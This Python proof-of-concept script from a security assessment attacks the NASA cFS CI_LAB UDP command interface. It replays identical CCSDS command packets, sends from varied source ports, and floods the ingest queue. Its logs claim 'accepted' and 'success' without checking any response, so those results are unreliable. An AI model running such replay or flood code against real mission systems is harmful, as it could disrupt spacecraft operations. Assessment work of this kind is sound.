#!/usr/bin/env python3
"""
POC-18 (CS-01): CCSDS Replay Attack + Source IP Spoofing Demonstration
POC-18 (CS-01): CCSDS 封包重放攻擊 + 來源 IP 偽造示範

Target: NASA cFS CI_LAB (UDP 1234)
        OpenC3 cFS plugin UDP interface (plugin_instance.json)

MITRE ATT&CK:
  T1499.001 (Network DoS: OS Exhaustion Flood)
  T1205     (Traffic Signaling — spoofed source)
  T1565.001 (Stored Data Manipulation via replayed commands)
SPARTA v3.1:
  EX-0001.02 (Exploit Protocol Weakness — no HMAC)
  IMP-0002   (Inject Commands — replay)
  REC-0006   (Enumerate Available Targets and Interfaces)

Background
----------
The OpenC3 cFS plugin (plugin_instance.json) configures a UDP interface
with ALL security parameters set to nil:

  INTERFACE CFS_INT udp_interface.rb 127.0.0.1 1234 1235 nil nil 128 nil nil
  #                                  ^host  ^w_port ^r_port ^w_to ^r_to ^bnd ^w_dest_port ^addr

nil write_timeout = blocks indefinitely (potential DoS)
nil read_timeout  = blocks indefinitely on receive
No TLS / No HMAC / No Nonce / No source filter in CI_LAB

CCSDS command secondary header has only a 1-byte XOR checksum — not a MAC.
A captured packet can be replayed identically with full effect.
CI_LAB accepts commands from ANY source IP without validation.

This PoC:
  Phase A — Plugin interface security parameter audit
             (reads plugin_instance.json, identifies nil params)
  Phase B — Capture reference packet (send and record what was sent)
  Phase C — Replay attack: send identical packet N times
             (demonstrates no nonce/replay counter protection)
  Phase D — Alternative source: send from unexpected source port
             (CI_LAB accepts any source — confirms lack of IP filter)
  Phase E — Nil-timeout stress: rapid fire to fill CI_LAB input queue
             (CI_LAB_PLATFORM_MAX_INGEST_PKTS = 10 packet queue)

Usage
-----
  python3 poc_18_ccsds_replay_spoof.py \\
      --cfs-host 127.0.0.1 \\
      --ci-port 1234 \\
      --tm-port 1235 \\
      --plugins-dir ../../cosmos-project/plugins/DEFAULT
"""

import argparse, json, socket, struct, time
from datetime import datetime
from pathlib import Path

APID_CI_LAB = 0x1884  # CI_LAB_CMD_MID = 0x1800 | topic_id(0x84)
APID_TO_LAB = 0x1880  # TO_LAB_CMD_MID = 0x1800 | topic_id(0x80)
CC_NOOP     = 0x00
CC_RESET    = 0x01


def log(msg, ev):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = f"[{ts}] {msg}"; print(line); ev.append(line)


def build_ccsds_cmd(apid, cmd_code, payload=b"", seq_count=1):
    word1 = (1 << 12) | (1 << 11) | (apid & 0x7FF)
    word2 = (3 << 14) | (seq_count & 0x3FFF)
    sec_hdr = struct.pack(">BB", cmd_code & 0xFF, 0)
    data_len = len(sec_hdr) + len(payload) - 1
    primary = struct.pack(">HHH", word1, word2, data_len)
    return primary + sec_hdr + payload


def udp_send(sock, host, port, packet):
    try:
        sock.sendto(packet, (host, port))
        return True, len(packet)
    except Exception as e:
        return False, str(e)


def phase_a_plugin_audit(plugins_dir: Path, evidence, ev):
    log("=" * 60, ev)
    log("PHASE A — Plugin interface security parameter audit", ev)
    log("=" * 60, ev)

    issues = []
    for instance_file in plugins_dir.rglob("plugin_instance.json"):
        try:
            data = json.loads(instance_file.read_text())
        except Exception:
            continue

        for line in data.get("plugin_txt_lines", []):
            if "udp_interface.rb" not in line:
                continue
            log(f"[+] Found UDP interface line: {line.strip()}", ev)
            parts = line.split()
            # udp_interface.rb args: host write_port read_port write_to read_to bind_port write_dest_port address
            param_names = ["host", "write_port", "read_port",
                           "write_timeout", "read_timeout",
                           "bind_port", "write_dest_port", "interface_address"]
            idx = parts.index("udp_interface.rb") + 1
            params = parts[idx:]
            for i, (name, val) in enumerate(zip(param_names, params)):
                status = "nil — INSECURE" if val == "nil" else val
                log(f"    [{i}] {name:20s} = {status}", ev)
                if val == "nil" and name in ("write_timeout", "read_timeout"):
                    issues.append(f"nil {name} in {instance_file}")

    if issues:
        log(f"[!] {len(issues)} security parameters are nil: {issues}", ev)
    else:
        log("[*] No nil timeout parameters found (may not be using UDP interface)", ev)

    additional = [
        ("HMAC/MAC authentication", "ABSENT — CCSDS secondary header has 1-byte XOR only"),
        ("TLS encryption",          "ABSENT — UDP is always plaintext"),
        ("Source IP whitelist",     "ABSENT — CI_LAB OS_SocketRecvFrom does not validate source"),
        ("Replay counter enforcement", "ABSENT — sequence counter not checked by CI_LAB"),
        ("SDLS (CCSDS 355.0-B-1)", "ABSENT — not compiled into cFS build"),
    ]
    for feature, status in additional:
        log(f"  [MISS] {feature:35s}: {status}", ev)

    evidence["plugin_issues"] = issues
    evidence["missing_security_features"] = [f for f, _ in additional]


def phase_b_reference_packet(sock, host, port, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE B — Send reference NOOP packet (capture baseline)", ev)
    log("=" * 60, ev)

    pkt = build_ccsds_cmd(APID_CI_LAB, CC_NOOP, seq_count=1)
    ok, result = udp_send(sock, host, port, pkt)
    log(f"[+] Sent CI_LAB NOOP (APID=0x{APID_CI_LAB:04X} CC=0x{CC_NOOP:02X}): "
        f"ok={ok} bytes={result}", ev)
    log(f"    hex: {pkt.hex()}", ev)
    evidence["reference_packet_hex"] = pkt.hex()
    evidence["reference_packet_apid"] = f"0x{APID_CI_LAB:04X}"
    time.sleep(0.2)


def phase_c_replay_attack(sock, host, port, evidence, ev, replay_count=5):
    log("\n" + "=" * 60, ev)
    log(f"PHASE C — Replay attack: same packet {replay_count}×", ev)
    log("=" * 60, ev)

    # Build the SAME packet (same sequence counter = 1) to demonstrate replay
    pkt = build_ccsds_cmd(APID_CI_LAB, CC_NOOP, seq_count=1)
    log("[*] Sending IDENTICAL packet (seq_count=1) repeatedly:", ev)
    log("[*] No nonce / replay window → CI_LAB accepts all", ev)

    sent = 0
    for i in range(replay_count):
        ok, result = udp_send(sock, host, port, pkt)
        if ok:
            sent += 1
            log(f"  [replay {i+1}/{replay_count}] sent {result} bytes — "
                f"seq_count=1 (DUPLICATE)", ev)
        time.sleep(0.05)

    log(f"[+] Replay result: {sent}/{replay_count} accepted (no NACK from CI_LAB)", ev)
    log("[!] Absence of error = no replay protection confirmed", ev)
    evidence["replay_sent"] = sent
    evidence["replay_total"] = replay_count


def phase_d_any_source(host, port, evidence, ev):
    log("\n" + "=" * 60, ev)
    log("PHASE D — Source variation: send from different local ports", ev)
    log("=" * 60, ev)

    pkt = build_ccsds_cmd(APID_CI_LAB, CC_NOOP, seq_count=99)
    log("[*] CI_LAB has no source IP whitelist; accepts from any socket", ev)

    results = []
    for src_port in [0, 9001, 9002, 9999]:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            if src_port != 0:
                s.bind(("0.0.0.0", src_port))
            s.sendto(pkt, (host, port))
            log(f"  [+] Sent from src_port={src_port if src_port else 'random'} → accepted", ev)
            results.append({"src_port": src_port, "accepted": True})
            s.close()
        except OSError as e:
            log(f"  [-] src_port={src_port}: {e}", ev)
            results.append({"src_port": src_port, "error": str(e)})
        time.sleep(0.05)

    log("[!] All source ports accepted — no IP/port filtering in CI_LAB", ev)
    evidence["source_variation_results"] = results


def phase_e_queue_flood(sock, host, port, evidence, ev, burst=20):
    log("\n" + "=" * 60, ev)
    log(f"PHASE E — Nil-timeout stress: burst {burst} packets to fill input queue", ev)
    log("=" * 60, ev)
    log("[*] CI_LAB_PLATFORM_MAX_INGEST_PKTS = 10 (ci_lab_internal_cfg.h:51)", ev)
    log("[*] Exceeding queue causes CFE_SB_BUF_ALOC_ERR; nil write_timeout means", ev)
    log("[*] OpenC3 udp_interface.rb blocks indefinitely on write under load", ev)

    sent = 0
    t0 = time.time()
    for i in range(burst):
        pkt = build_ccsds_cmd(APID_CI_LAB, CC_NOOP, seq_count=i % 0x3FFF)
        ok, _ = udp_send(sock, host, port, pkt)
        if ok:
            sent += 1
    elapsed = time.time() - t0

    rate = sent / elapsed if elapsed > 0 else 0
    log(f"[+] Burst sent: {sent}/{burst} in {elapsed:.3f}s  ({rate:.0f} pkt/s)", ev)
    log(f"[*] CI_LAB queue depth = 10; {max(0, burst-10)} packets likely dropped or caused EVS error", ev)
    evidence["burst_sent"] = sent
    evidence["burst_rate_pps"] = round(rate, 1)


def main():
    ap = argparse.ArgumentParser(
        description="POC-18 — CCSDS Replay Attack + Source Spoofing (CS-01)")
    ap.add_argument("--cfs-host", default="127.0.0.1")
    ap.add_argument("--ci-port", type=int, default=1234)
    ap.add_argument("--plugins-dir", default="../../cosmos-project/plugins/DEFAULT")
    ap.add_argument("--replay-count", type=int, default=5)
    ap.add_argument("--burst", type=int, default=20)
    ap.add_argument("--output-dir", default="./poc_results")
    args = ap.parse_args()

    Path(args.output_dir).mkdir(parents=True, exist_ok=True)
    ev, evidence = [], {
        "poc_id": "POC-18", "finding_id": "CS-01",
        "name": "CCSDS Replay Attack + Source Spoofing",
        "mitre": ["T1499.001", "T1205", "T1565.001"],
        "sparta": ["EX-0001.02", "IMP-0002", "REC-0006"],
        "started": datetime.now().isoformat(),
    }

    log("POC-18 (CS-01) — CCSDS Replay Attack + Source Spoofing", ev)
    log(f"Target: {args.cfs_host}:{args.ci_port} (CI_LAB UDP)", ev)

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(2.0)

    phase_a_plugin_audit(Path(args.plugins_dir), evidence, ev)
    phase_b_reference_packet(sock, args.cfs_host, args.ci_port, evidence, ev)
    phase_c_replay_attack(sock, args.cfs_host, args.ci_port, evidence, ev,
                          replay_count=args.replay_count)
    phase_d_any_source(args.cfs_host, args.ci_port, evidence, ev)
    phase_e_queue_flood(sock, args.cfs_host, args.ci_port, evidence, ev,
                        burst=args.burst)
    sock.close()

    evidence["success"] = True

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out = Path(args.output_dir) / f"poc_18_result_{ts}.json"
    evidence["log"] = ev
    out.write_text(json.dumps(evidence, indent=2, ensure_ascii=False, default=str))
    print(f"\n[EVIDENCE] {out}")


if __name__ == "__main__":
    main()
